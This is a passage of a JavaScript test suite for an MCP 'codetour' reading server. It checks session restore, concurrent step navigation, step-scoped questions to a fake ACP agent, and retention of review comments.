    assert.equal(restored.structuredContent?.revision, 1);
  });
});

test("a target that disappeared reuses no undue state on restore (ticket #464)", { timeout: 60000 }, async () => {
  await withMcpAppServer({ "a.tour": { title: "Alpha", steps: twoStepTour.steps }, "b.tour": otherTour }, async ({ client, root }) => {
    const opened = await openAndRead(client);
    const sessionId = opened.structuredContent?.sessionId;
    // Discovery sorts by title: "Alpha" opens first.
    assert.equal(opened.structuredContent?.selectedTourId, tourId(root, "a.tour"));
    await client.callTool({
      name: "codetour_step",
      arguments: { sessionId, tourId: tourId(root, "a.tour"), stepIndex: 1 }
    });
    const before = await openAndRead(client, sessionId);
    assert.equal(before.structuredContent?.selectedIndex, 1);

    // The Tour the session was reading disappears from the workspace.
    rmSync(path.join(root, ".tours", "a.tour"), { force: true });
    const restored = await openAndRead(client, sessionId);
    assert.equal(
      restored.structuredContent?.selectedTourId,
      tourId(root, "b.tour"),
      "reading falls back to a Tour that still exists"
    );
    assert.equal(restored.structuredContent?.selectedIndex, 0);
    assert.ok(
      restored.structuredContent?.revision > before.structuredContent?.revision,
      "the fallback is a selection change, not a silent reuse of the disappeared target"
    );
    assert.equal(restored.structuredContent?.sessionId, sessionId, "the same session continues");

    // When every Tour is gone, the session says so and selects nothing — it
    // does not keep reading a Tour that no longer exists.
    rmSync(path.join(root, ".tours", "b.tour"), { force: true });
    const emptied = await openAndRead(client, sessionId);
    assert.equal(emptied.structuredContent?.selectedTourId, null);
    assert.equal(emptied.structuredContent?.step, null);
    assert.equal(emptied.structuredContent?.message, "No Tours in this workspace.");
  });
});

test("concurrent navigation keeps one consistent selection with monotonic revisions (ticket #464)", { timeout: 60000 }, async () => {
  await withMcpAppServer({ "sample.tour": threeStepTour }, async ({ client, root }) => {
    const opened = await openAndRead(client);
    const sessionId = opened.structuredContent?.sessionId;
    const tourId = opened.structuredContent?.selectedTourId;

    // Two selections arrive back to back on one session. A stalled operation
    // must not overwrite the newer selection with a stale result.
    const [toMiddle, toNext] = await Promise.all([
      client.callTool({ name: "codetour_step", arguments: { sessionId, tourId, stepIndex: 1 } }),
      client.callTool({ name: "codetour_step", arguments: { sessionId, tourId, stepIndex: 2 } })
    ]);
    assert.notEqual(toMiddle.isError, true);
    assert.notEqual(toNext.isError, true);
    const revisions = [toMiddle.structuredContent?.revision, toNext.structuredContent?.revision].sort();
    assert.deepEqual(revisions, [1, 2], "both changes applied, with monotonic revisions");

    // The final state is exactly the latest revision's selection — never a
    // torn mix of the two responses.
    const latest = toMiddle.structuredContent?.revision === 2 ? toMiddle : toNext;
    const final = await openAndRead(client, sessionId);
    assert.equal(final.structuredContent?.revision, 2);
    assert.equal(final.structuredContent?.selectedIndex, latest.structuredContent?.selectedIndex);
    assert.equal(final.structuredContent?.step?.title, latest.structuredContent?.step?.title);
  });
});

test("explicit Tour Step questions ride the shared conversation engine on the spawned server (ticket #465)", { timeout: 90000 }, async () => {
  // The machine names its one agent through the CODETOUR_ACP_* escape hatch
  // the terminal reader already has (ADR 0033), pointed at the deterministic
  // fake ACP agent the package builds. Everything between the official client
  // and that agent is the shipped path: the reading-session manager, the
  // conversation composition, the shared StepConversations engine, the real
  // Agent Controller and the ACP session a Step's question opens.
  const fakeAgent = path.join(packageDir, "..", "..", "packages", "agent-management", "dist", "src", "fakeAcpAgent.js");
  await withMcpAppServer(
    { "sample.tour": twoStepTour },
    async ({ client, root }) => {
      const log = path.join(root, "agent.log");
      const records = () => {
        try {
          return readFileSync(log, "utf8").split("\n").filter(line => line.trim()).map(line => JSON.parse(line));
        } catch {
          return [];
        }
      };
      const prompts = () =>
        records()
          .filter(record => record.method === "session/prompt")
          .map(record => record.params.prompt.map(block => block.text));
      const promptSessionIds = () =>
        records().filter(record => record.method === "session/prompt").map(record => record.params.sessionId);
      const sessionsOpened = () => records().filter(record => record.method === "session/new").length;

      // The View's flow (#461 + #464): open, then fetch the reading.
      const opened = await client.callTool({ name: "show_codetour", arguments: {} });
      assert.notEqual(opened.isError, true);
      const sessionId = opened.structuredContent?.sessionId;
      const reading = await client.callTool({ name: "codetour_reading", arguments: { sessionId } });
      assert.notEqual(reading.isError, true);
      const tourId = reading.structuredContent?.selectedTourId;

      // Opening and reading started nothing that could answer.
      assert.deepEqual(records(), [], "opening and reading start no probe and no agent process");

      // A, first question: the message that opens the technical session
      // carries the Step Context — description, code window, Code Provenance —
      // and the question last (ADR 0042, ADR 0043).
      const asked = await client.callTool({
        name: "codetour_ask",
        arguments: { sessionId, revision: reading.structuredContent?.revision, question: "Why first?" }
      });
      assert.notEqual(asked.isError, true);
      assert.equal(asked.structuredContent?.sessionId, sessionId);
      const exchanges = asked.structuredContent?.conversation?.exchanges ?? [];
      assert.equal(exchanges.length, 1);
      assert.equal(exchanges[0].question, "Why first?");
      assert.equal(exchanges[0].answer, "Tour answer, part two.");
      let blocks = prompts();
      assert.equal(blocks.length, 1, "one question, one prompt");
      assert.ok(blocks[0][0].includes("Description: First description"), `Expected the description in:\n${blocks[0][0]}`);
      assert.ok(blocks[0][0].includes("export const first = 1;"), "the displayed code travels");
      assert.ok(blocks[0][0].includes("Code provenance:"), `Expected the Code Provenance in:\n${blocks[0][0]}`);
      assert.equal(blocks[0][blocks[0].length - 1], "Why first?", "the question comes last");
      assert.equal(sessionsOpened(), 2, "the probe's session, then the Step's one session");

      // A, follow-up: the question alone, on the same technical session.
      const followUp = await client.callTool({
        name: "codetour_ask",
        arguments: { sessionId, revision: reading.structuredContent?.revision, question: "And then?" }
      });
      assert.notEqual(followUp.isError, true);
      blocks = prompts();
      assert.equal(blocks.length, 2);
      assert.deepEqual(blocks[1], ["And then?"], "a follow-up sends the question and nothing else");
      assert.equal(promptSessionIds()[0], promptSessionIds()[1], "the same session answers both");
      assert.equal(sessionsOpened(), 2, "no new session for the follow-up");

      // B: the change of Step releases A's session; B's question opens its
      // own, grounded in B's passage with none of A's exchanges.
      const moved = await client.callTool({
        name: "codetour_step",
        arguments: { sessionId, tourId, stepIndex: 1 }
      });
      assert.notEqual(moved.isError, true);
      assert.deepEqual(moved.structuredContent?.conversation?.exchanges, [], "B holds no exchanges yet");
      const askedB = await client.callTool({
        name: "codetour_ask",
        arguments: { sessionId, revision: moved.structuredContent?.revision, question: "Why second?" }
      });
      assert.notEqual(askedB.isError, true);
      blocks = prompts();
      assert.equal(blocks.length, 3);
      assert.ok(blocks[2][0].includes("Description: Second description"), `Expected B's description in:\n${blocks[2][0]}`);
      assert.ok(!blocks[2].join("\n").includes("First description"), "A never grounds B's question");
      assert.equal(blocks[2].length, 2, "no history belongs to B yet");

      // Return to A: the reading carries A's conversation, and the next
      // question reopens a session whose first message reinjects A's
      // completed exchanges, oldest first, exactly once.
      const back = await client.callTool({
        name: "codetour_step",
        arguments: { sessionId, tourId, stepIndex: 0 }
      });
      assert.notEqual(back.isError, true);
      const found = back.structuredContent?.conversation?.exchanges ?? [];
      assert.equal(found.length, 2, "the return finds A's two exchanges");
      assert.equal(found[0].question, "Why first?");
      assert.equal(found[1].question, "And then?");
      const askedBack = await client.callTool({
        name: "codetour_ask",
        arguments: { sessionId, revision: back.structuredContent?.revision, question: "Back again?" }
      });
      assert.notEqual(askedBack.isError, true);
      blocks = prompts();
      assert.equal(blocks.length, 4);
      const reopened = blocks[3];
      assert.ok(reopened[0].includes("Description: First description"), "A is grounded again");
      assert.ok(
        reopened.some(block => block.includes("Previous exchanges of this tour step conversation, oldest first:")),
        `Expected A's history in:\n${reopened.join("\n")}`
      );
      assert.ok(reopened.some(block => block.includes("Reader: Why first?")));
      assert.ok(reopened.some(block => block.includes("Reader: And then?")));
      assert.ok(!reopened.join("\n").includes("Why second?"), "B's exchanges never travel");
      assert.equal(reopened[reopened.length - 1], "Back again?");
      assert.equal(sessionsOpened(), 4, "the return reopened a session for A");

      // Close: the reading session ends and its agent is released.
      const closed = await client.callTool({ name: "codetour_close", arguments: { sessionId } });
      assert.notEqual(closed.isError, true);
      assert.equal(closed.structuredContent?.closed, true);
      const refused = await client.callTool({ name: "codetour_reading", arguments: { sessionId } });
      assert.equal(refused.isError, true, "a closed identity is refused");
    },
    {
      "src/first.ts": "export const first = 1;\n",
      "src/second.ts": "export const second = 2;\n"
    },
    root => ({
      CODETOUR_ACP_COMMAND: process.execPath,
      CODETOUR_ACP_ARGS: fakeAgent + " " + path.join(root, "agent.log")
    })
  );
});

test("review comments ride the Core retention and the explicit analysis action on the spawned server (ticket #469)", { timeout: 90000 }, async () => {
  // The machine names its one agent through the CODETOUR_ACP_* escape hatch,
  // pointed at the deterministic fake ACP agent. Everything between the
  // official client and that agent is the shipped path: the reading-session
  // manager, the Core review-comment retention under the workspace's own Git
  // directory, the conversation composition and the shared StepConversations
  // engine. Reading and writing comments must start no agent; only the
  // explicit analysis action sends the selected comments.
  const fakeAgent = path.join(packageDir, "..", "..", "packages", "agent-management", "dist", "src", "fakeAcpAgent.js");
  await withMcpAppServer(
    { "sample.tour": twoStepTour },
    async ({ client, root }) => {
      const log = path.join(root, "agent.log");
      const records = () => {
        try {
          return readFileSync(log, "utf8").split("\n").filter(line => line.trim()).map(line => JSON.parse(line));
        } catch {
          return [];
        }
      };
      const prompts = () =>
        records()
          .filter(record => record.method === "session/prompt")
          .map(record => record.params.prompt.map(block => block.text));

      // The View's flow (#461 + #464): open, then fetch the reading.
      const opened = await client.callTool({ name: "show_codetour", arguments: {} });
      assert.notEqual(opened.isError, true);
      const sessionId = opened.structuredContent?.sessionId;
      const reading = await client.callTool({ name: "codetour_reading", arguments: { sessionId } });
      assert.notEqual(reading.isError, true);

      // The bundled UI carries the surfaces the review comments render into.
      const resource = await client.readResource({ uri: "ui://codetour/reader" });
      const html = resource.contents[0]?.text ?? "";
      for (const id of ["reviewSection", "reviewList", "reviewBody", "reviewAdd", "reviewAsk"]) {
        assert.ok(html.includes(`id="${id}"`), "the bundle carries #" + id);
      }

      // Annotating is model-free and attaches to the displayed target.
      const first = await client.callTool({
        name: "codetour_review_comment",
        arguments: { sessionId, revision: reading.structuredContent?.revision, body: "Name this constant better." }
      });
      assert.notEqual(first.isError, true);
      assert.deepEqual(first.structuredContent?.comment?.target, {
        tourId: reading.structuredContent?.selectedTourId,
        stepIndex: 0,
        file: "src/first.ts",
        line: 1
      });
      const second = await client.callTool({
        name: "codetour_review_comment",
        arguments: { sessionId, revision: reading.structuredContent?.revision, body: "Should this be exported?", line: 1 }
      });
      assert.notEqual(second.isError, true);
      assert.deepEqual(records(), [], "annotating starts no probe and no agent process");

      // Listing is model-free too, and returns the Step's comments oldest first.
      const listed = await client.callTool({ name: "codetour_review_comments", arguments: { sessionId } });
      assert.notEqual(listed.isError, true);
      assert.deepEqual(
        (listed.structuredContent?.comments ?? []).map(c => c.body),
        ["Name this constant better.", "Should this be exported?"]
      );
      assert.deepEqual(records(), [], "listing starts no probe and no agent process");

      // The explicit action sends the selected comment and the Step Context,
      // and nothing of the unselected one.
      const asked = await client.callTool({
        name: "codetour_review_ask",
        arguments: {
          sessionId,
          revision: reading.structuredContent?.revision,
          commentIds: [first.structuredContent?.comment?.id],
          question: "Better name?"
        }
      });
      assert.notEqual(asked.isError, true);
      const blocks = prompts();
      assert.equal(blocks.length, 1, "one explicit action, one prompt");
      assert.ok(blocks[0][0].includes("Description: First description"), `Expected the description in:\n${blocks[0][0]}`);
      assert.ok(blocks[0][0].includes("export const first = 1;"), "the displayed code travels");
      assert.ok(blocks[0][0].includes("Code provenance:"), `Expected the Code Provenance in:\n${blocks[0][0]}`);
      assert.equal(
        blocks[0][blocks[0].length - 1],
        "Analyze the selected review comments on this tour step, in the step context this session opened with.\n" +
          "\n" +
          "Selected review comments, oldest first:\n" +
          "1. src/first.ts:1 — Name this constant better.\n" +
          "\n" +
          "The reader asks: Better name?",
        "the demand comes last, with the selected comment only"
      );
      assert.ok(!blocks[0].join("\n").includes("Should this be exported?"), "the unselected comment is never sent");

      // Reopening the reader — a closed session and a fresh one on the same
      // spawned server — rereads the retained comments from disk.
      const closed = await client.callTool({ name: "codetour_close", arguments: { sessionId } });
      assert.notEqual(closed.isError, true);
      const reopened = await client.callTool({ name: "show_codetour", arguments: {} });
      const reopenedId = reopened.structuredContent?.sessionId;
      assert.notEqual(reopenedId, sessionId, "a reopening starts a new reading session");
      const reread = await client.callTool({ name: "codetour_review_comments", arguments: { sessionId: reopenedId } });
      assert.notEqual(reread.isError, true);
      assert.deepEqual(
        (reread.structuredContent?.comments ?? []).map(c => c.body),
        ["Name this constant better.", "Should this be exported?"],
        "the reopened reader rereads the retained comments"
      );
    },
    {
      "src/first.ts": "export const first = 1;\n",
      "src/second.ts": "export const second = 2;\n"
    },
    root => ({
      CODETOUR_ACP_COMMAND: process.execPath,
      CODETOUR_ACP_ARGS: fakeAgent + " " + path.join(root, "agent.log")
    })
  );
});
